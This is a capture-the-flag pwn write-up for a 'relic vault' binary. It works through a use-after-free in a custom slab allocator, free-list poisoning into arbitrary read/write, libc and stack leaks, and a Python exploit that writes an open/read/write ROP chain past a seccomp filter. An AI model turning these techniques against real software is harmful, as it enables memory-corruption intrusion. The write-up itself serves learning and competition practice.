# Reliquary
**Category:** Pwn · **Points:** 150

## The challenge
`reliquary` is a 64-bit menu-driven "relic vault" (forge / inspect / reforge / discard / leave) with full mitigations on: Full RELRO, canary, NX, PIE and FORTIFY, plus a seccomp filter that only allows an open/read/write set of syscalls (no `execve`). Instead of using the glibc heap it ships its own slab allocator: a 256-entry arena of 0x30-byte slots in `.bss` with a LIFO free-list whose "next" pointer lives at offset 0 of each freed slot. Each relic is a 0x30 struct `{next, len, data_ptr, ...}` and its data buffer is a separate 0x30 slab; a 16-entry `slots[]` table tracks live relics.

## Approach & solution
**The bug.** `discard` pushes *both* the relic struct and its data buffer back onto the free-list, but never clears `slots[index]`. That leaves a dangling pointer (use-after-free) and lets the same slot be inspected/reforged/discarded again. Because the allocator trusts the offset-0 "next" field of a freed slot, reforging a discarded relic overwrites the free-list link — classic free-list poisoning giving arbitrary allocation.

**Primitives.** Forge three relics and discard all three, so slots 0/1/2 dangle over known arena offsets (the allocator is a deterministic bump allocator, so every address is `base + 0x40e0 + i*0x30`).
- *PIE leak:* after discarding, the first freed data slab holds a free-list pointer back into the arena. `inspect(0)` `write()`s it out → defeats PIE.
- *Arbitrary R/W:* `reforge(0)` poisons the free-list head's next pointer to `&slots[]` (binary_base+0x4040). The next `forge` then returns `&slots[]` as a *data buffer*, so the `read()` into it rewrites the slots table. I point `slots[0]` at a controllable slab (my "fake relic") and keep `slots[2]` pointing at a freed struct whose data still aliases that slab. Now `reforge(2)` sets the fake relic's `len`/`data_ptr` fields, `inspect(0)` gives arbitrary read, and `reforge(0)` gives arbitrary write — all without clobbering.

**Leaks → shell-less flag read.** Arbitrary read of the binary's `stdout` FILE pointer (`base+0x4020`) yields libc base; reading libc `environ` yields a stack address. I scan the stack for the value `libc+0x29d90` (the return address pushed by `__libc_start_call_main`'s `call rax` into `main`) to locate `main`'s saved return slot, then arbitrary-write an open/read/write ROP chain there. Choosing **leave** makes `main` return into the chain.

Because seccomp forbids `execve`, the chain is pure ORW. The opened fd isn't guaranteed to be 3, so I move the `open()` return into `rdi` with `xchg edi, eax ; ret`:

```python
# arbitrary R/W built from the slab UAF (helpers: aread/awrite via the fake relic)
io_stdout = u64(aread(base+0x4020, 8));  libc.address = io_stdout - libc.sym['_IO_2_1_stdout_']
stack     = u64(aread(libc.sym['environ'], 8))
# locate main's saved return (pushed by call rax in __libc_start_call_main = libc+0x29d90)
ret_target = libc.address + 0x29d90
dump = aread(stack-0x1000, 0x1000)
ret_slot = next(stack-0x1000+i for i in range(0,len(dump),8) if u64(dump[i:i+8])==ret_target)

awrite(scratch, b'/flag.txt\0')
pop_rdi, pop_rsi = libc.address+0x2a3e5, libc.address+0x2be51
pop_rdx_rbx, xchg = libc.address+0x90399, libc.address+0x164e3e
chain  = p64(pop_rdi)+p64(scratch)+p64(pop_rsi)+p64(0)+p64(libc.sym['open'])
chain += p64(xchg)                                   # rdi = fd
chain += p64(pop_rsi)+p64(flagbuf)+p64(pop_rdx_rbx)+p64(0x100)+p64(0)+p64(libc.sym['read'])
chain += p64(pop_rdi)+p64(1)+p64(pop_rsi)+p64(flagbuf)+p64(pop_rdx_rbx)+p64(0x100)+p64(0)+p64(libc.sym['write'])
awrite(ret_slot, chain)
menu(5)   # "leave" -> main returns into the ROP chain
```

The service runs as `/reliquary`, and the flag sits at `/flag.txt` (reachable as `flag.txt` too). Running the exploit against `nc 20.207.193.56 9101` dumps the flag.

## Flag
```
BYPASS_CTF{sl4b_uaf_d3r1v3d_l34ks_orw_345b817a}
```
